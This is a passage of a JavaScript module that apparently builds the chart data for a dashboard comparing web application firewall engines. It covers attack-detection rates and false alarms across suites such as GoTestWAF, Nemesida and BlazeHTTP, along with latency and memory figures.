      n: cells.fastsyntax_v13_3.total,
      isBenign,
      isSummary: true,
      advantage: isBenign ? Number((cmp - fs).toFixed(1)) : Number((fs - cmp).toFixed(1)),
      rawDelta: Number((fs - cmp).toFixed(1)),
      cells,
    };
  };

  if (view === "holdout_g" && sg) {
    const atkRows = makeRows(sg, "base_attack", false);
    atkRows.push(makeSummary(sg, "base_attack", "Holdout G Attacks Subtotal", false));
    const benRows = makeRows(sg, "benign", true);
    benRows.push(makeSummary(sg, "benign", "Holdout G Benign Subtotal", true));
    return [
      {
        title: "BLIND HOLDOUT G ATTACKS CAUGHT (%) · Higher is better →",
        mobileTitle: "HOLDOUT G ATTACKS (%) · Higher is better →",
        isBenign: false,
        domainMax: 100,
        rows: atkRows,
      },
      {
        title: "FALSE ALARMS ON LONG-DOC & API BENIGN TRAFFIC (%) · ← Lower is better (0% ideal)",
        mobileTitle: "HOLDOUT G FALSE ALARMS (%) · ← Lower is better",
        isBenign: true,
        domainMax: 100,
        rows: benRows,
      },
    ];
  }

  if (view === "gotestwaf" && data.gotestwaf_grouped) {
    const grp = data.gotestwaf_grouped;
    const atkKeys = Object.keys(grp.fastsyntax_v13_3.attacks);
    const atkRows = atkKeys.map((bk) => {
      const cells = {};
      for (const ek of ENGINE_ORDER) {
        const s = grp[ek].attacks[bk];
        cells[ek] = { blocked: s.blocked, total: s.total, pct: s.pct };
      }
      const fs = cells.fastsyntax_v13_3.pct;
      const cmp = cells[compareKey].pct;
      return {
        rawKey: bk,
        label: SUBGROUP_LABELS[bk] || bk,
        n: cells.fastsyntax_v13_3.total,
        isBenign: false,
        isSummary: false,
        advantage: Number((fs - cmp).toFixed(1)),
        rawDelta: Number((fs - cmp).toFixed(1)),
        cells,
      };
    });
    atkRows.sort((a, b) => b.advantage - a.advantage || b.n - a.n);

    // Add Plain+URL subtotal and All Attacks subtotal
    const puCells = {};
    const allCells = {};
    for (const ek of ENGINE_ORDER) {
      const pu = data.gotestwaf_plain_url[ek];
      puCells[ek] = { blocked: pu.attacks_blocked, total: pu.attacks_total, pct: Number(pu.recall_pct.toFixed(1)) };
      const sm = data.suites.gotestwaf[ek].summary;
      allCells[ek] = { blocked: sm.attacks_blocked, total: sm.attacks_total, pct: Number(sm.recall_pct.toFixed(1)) };
    }
    atkRows.push({
      rawKey: "TOTAL_PU",
      label: "Plain + URL Attacks Subtotal (excl. Base64Flat)",
      n: puCells.fastsyntax_v13_3.total,
      isBenign: false,
      isSummary: true,
      advantage: Number((puCells.fastsyntax_v13_3.pct - puCells[compareKey].pct).toFixed(1)),
      rawDelta: Number((puCells.fastsyntax_v13_3.pct - puCells[compareKey].pct).toFixed(1)),
      cells: puCells,
    });
    atkRows.push({
      rawKey: "TOTAL_ALL",
      label: "All GoTestWAF Attacks (incl. Base64Flat)",
      n: allCells.fastsyntax_v13_3.total,
      isBenign: false,
      isSummary: true,
      advantage: Number((allCells.fastsyntax_v13_3.pct - allCells[compareKey].pct).toFixed(1)),
      rawDelta: Number((allCells.fastsyntax_v13_3.pct - allCells[compareKey].pct).toFixed(1)),
      cells: allCells,
    });

    const benCells = {};
    for (const ek of ENGINE_ORDER) {
      const s = grp[ek].benign.gtw_benign_false_pos;
      benCells[ek] = { blocked: s.blocked, total: s.total, pct: s.pct };
    }
    const benRows = [
      {
        rawKey: "gtw_benign_false_pos",
        label: SUBGROUP_LABELS.gtw_benign_false_pos,
        n: benCells.fastsyntax_v13_3.total,
        isBenign: true,
        isSummary: false,
        advantage: Number((benCells[compareKey].pct - benCells.fastsyntax_v13_3.pct).toFixed(1)),
        rawDelta: Number((benCells.fastsyntax_v13_3.pct - benCells[compareKey].pct).toFixed(1)),
        cells: benCells,
      },
    ];

    return [
      {
        title: "EXTERNAL GOTESTWAF ATTACKS CAUGHT (%) · Higher is better →",
        mobileTitle: "GOTESTWAF ATTACKS (%) · Higher is better →",
        isBenign: false,
        domainMax: 100,
        rows: atkRows,
      },
      {
        title: "GOTESTWAF FALSE-POSITIVE TEXTS (%) · ← Lower is better (0% ideal)",
        mobileTitle: "GOTESTWAF FALSE ALARMS (%) · ← Lower is better",
        isBenign: true,
        domainMax: 40,
        rows: benRows,
      },
    ];
  }

  if (view === "suite_e" && se) {
    const atkRows = makeRows(se, "base_attack", false);
    atkRows.push(makeSummary(se, "base_attack", "3rd-Party Attacks Subtotal", false));
    const strRows = makeRows(se, "evasion", false);
    strRows.push(makeSummary(se, "evasion", "Gray-Box Stress Subtotal", false));
    const benRows = makeRows(se, "benign", true);
    benRows.push(makeSummary(se, "benign", "Unseen Benign Subtotal", true));
    return [
      {
        title: "ONE-SHOT COLD BLIND ATTACKS CAUGHT (%) · Higher is better →",
        mobileTitle: "SUITE E ATTACKS (%) · Higher is better →",
        isBenign: false,
        domainMax: 100,
        rows: atkRows,
      },
      {
        title: "GRAY-BOX ADVERSARIAL STRESS CAUGHT (%) · Higher is better →",
        mobileTitle: "GRAY-BOX STRESS (%) · Higher is better →",
        isBenign: false,
        domainMax: 100,
        rows: strRows,
      },
      {
        title: "FALSE ALARMS ON UNSEEN BENIGN TRAFFIC (%) · ← Lower is better (0% ideal)",
        mobileTitle: "FALSE ALARMS (%) · ← Lower is better (0% ideal)",
        isBenign: true,
        domainMax: 100,
        rows: benRows,
      },
    ];
  }

  if (view === "suite_d" && sd) {
    const atkRows = makeRows(sd, "base_attack", false);
    atkRows.push(makeSummary(sd, "base_attack", "3rd-Party Attacks Subtotal", false));
    const strRows = makeRows(sd, "evasion", false);
    strRows.push(makeSummary(sd, "evasion", "Gray-Box Stress Subtotal", false));
    const benRows = makeRows(sd, "benign", true);
    benRows.push(makeSummary(sd, "benign", "Unseen Benign Subtotal", true));
    return [
      {
        title: "CROSS-DATASET ATTACKS CAUGHT (%) · Higher is better →",
        mobileTitle: "SUITE D ATTACKS (%) · Higher is better →",
        isBenign: false,
        domainMax: 100,
        rows: atkRows,
      },
      {
        title: "GRAY-BOX ADVERSARIAL STRESS CAUGHT (%) · Higher is better →",
        mobileTitle: "GRAY-BOX STRESS (%) · Higher is better →",
        isBenign: false,
        domainMax: 100,
        rows: strRows,
      },
      {
        title: "FALSE ALARMS ON UNSEEN BENIGN TRAFFIC (%) · ← Lower is better (0% ideal)",
        mobileTitle: "FALSE ALARMS (%) · ← Lower is better (0% ideal)",
        isBenign: true,
        domainMax: 100,
        rows: benRows,
      },
    ];
  }

  if (view === "nemesida") {
    const rows = makeRows(sb, "evasion", false);
    rows.push(makeSummary(sb, "evasion", "Nemesida Total (17 categories)", false));
    return [
      {
        title: "ATTACKS CAUGHT (%) · Higher is better →",
        mobileTitle: "ATTACKS CAUGHT (%) · Higher is better →",
        isBenign: false,
        domainMax: 100,
        rows,
      },
    ];
  }

  if (view === "wcp2026") {
    const rows = makeRows(sc, "base_attack", false);
    rows.push(makeSummary(sc, "base_attack", "WCP-2026 Total (7 categories)", false));
    return [
      {
        title: "ATTACKS CAUGHT (%) · Higher is better →",
        mobileTitle: "ATTACKS CAUGHT (%) · Higher is better →",
        isBenign: false,
        domainMax: 100,
        rows,
      },
    ];
  }

  if (view === "blazehttp") {
    return [
      {
        title: "REAL-WORLD ATTACKS CAUGHT (%) · Higher is better →",
        mobileTitle: "ATTACKS CAUGHT (%) · Higher is better →",
        isBenign: false,
        domainMax: 100,
        rows: makeRows(sb, "base_attack", false),
      },
      {
        title: "FALSE ALARMS ON NORMAL TRAFFIC (%) · ← Lower is better (0% ideal)",
        mobileTitle: "FALSE ALARMS (%) · ← Lower is better (0% ideal)",
        isBenign: true,
        domainMax: 100,
        rows: makeRows(sb, "benign", true),
      },
    ];
  }

  if (view === "mutators") {
    const rows = makeRows(sa, "evasion", false);
    rows.push(makeSummary(sa, "evasion", "Evasion Total (10 tricks)", false));
    return [
      {
        title: "DISGUISED ATTACKS CAUGHT (%) · Higher is better →",
        mobileTitle: "DISGUISED ATTACKS (%) · Higher is better →",
        isBenign: false,
        domainMax: 100,
        rows,
      },
    ];
  }

  const atkRows = makeRows(sa, "base_attack", false);
  atkRows.push(makeSummary(sa, "base_attack", "Base Attacks Subtotal", false));
  const benRows = makeRows(sa, "benign", true);
  benRows.push(makeSummary(sa, "benign", "Normal Traffic Subtotal", true));
  return [
    {
      title: "UNSEEN BASE ATTACKS CAUGHT (%) · Higher is better →",
      mobileTitle: "BASE ATTACKS (%) · Higher is better →",
      isBenign: false,
      domainMax: 100,
      rows: atkRows,
    },
    {
      title: "FALSE ALARMS ON NORMAL TRAFFIC (%) · ← Lower is better (0% ideal)",
      mobileTitle: "FALSE ALARMS (%) · ← Lower is better (0% ideal)",
      isBenign: true,
      domainMax: 40,
      rows: benRows,
    },
  ];
}

export function getLatencyAndRam(data, profile) {
  const sa = data.suites.suite_a;
  const p50s = ENGINE_ORDER.map((k) => sa[k].latency[profile].p50_ms);
  const minP50 = Math.min(...p50s);

  return ENGINE_ORDER.map((key) => {
    const meta = data.engine_meta[key];
    const lat = sa[key].latency[profile];
    const fp = data.footprint[key];
    const ratio = lat.p50_ms / Math.max(0.001, minP50);
    const isFastest = lat.p50_ms <= minP50 + 0.0005;
    const speedTag = isFastest
      ? "FASTEST"
      : ratio <= 1.06
      ? `${ratio.toFixed(2)}× (tie)`
      : ratio >= 10
      ? `${Math.round(ratio)}× slower`
      : `${ratio.toFixed(1)}× slower`;
    return {
      key,
      short: meta.short,
      color: ENGINE_STYLE[key].color,
      p50: lat.p50_ms,
      p95: lat.p95_ms,
      p99: lat.p99_ms,
      rps: lat.rps,
      isFastest,
      speedTag,
      idleRam: fp.idle_4w.total_mib,
      loadedRam: fp.loaded_4w.total_mib,
      idleProxyRam: fp.idle_4w.proxy_mib,
      idleSidecarRam: fp.idle_4w.sidecar_mib,
      loadedProxyRam: fp.loaded_4w.proxy_mib,
      loadedSidecarRam: fp.loaded_4w.sidecar_mib,
    };
  });
}

export default {
  ENGINE_ORDER,
  ALL_ENGINES,
  ENGINE_STYLE,
  SUBGROUP_LABELS,
  WIRE_PAYLOAD_TEXT,
  CASCADE_MODES,
  PIPELINE_STAGES,
  PIPELINE_SCENARIOS,
  getOverviewPoints,
  getWireMatrix,
  simulateWindowCascade,
  getBreakdownSections,
  getLatencyAndRam,
};
